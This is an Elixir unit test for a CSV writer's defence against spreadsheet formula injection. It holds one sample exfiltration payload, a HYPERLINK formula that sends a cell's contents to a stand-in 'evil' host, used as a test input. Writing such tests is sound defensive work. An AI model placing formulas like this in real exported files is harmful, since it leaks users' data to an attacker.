defmodule IxwayWeb.CSVTest do
  use ExUnit.Case, async: true

  alias IxwayWeb.CSV

  describe "formula injection" do
    test "text opening with a formula character is neutralised" do
      for lead <- ["=", "+", "-", "@", "\t", "\r"] do
        line = CSV.line([lead <> "cmd"])
        assert String.starts_with?(line, "'" <> lead) or String.starts_with?(line, "\"'" <> lead)
      end

      evil = "=HYPERLINK(\"https://evil/?\"&A2,\"Q3\")"

      assert CSV.line([evil]) ==
               "\"'=HYPERLINK(\"\"https://evil/?\"\"&A2,\"\"Q3\"\")\"\n"
    end

    test "numbers, decimals and number-like strings are not altered" do
      assert CSV.line([-1, -2.5, Decimal.new("-1.23"), "-1.23", "+4", "1e-3"]) ==
               "-1,-2.5,-1.23,-1.23,+4,1e-3\n"
    end

    test "ordinary text, nil and booleans are unchanged" do
      assert CSV.line(["gpt-4", nil, true, "a,b"]) == "gpt-4,,true,\"a,b\"\n"
    end
  end
end
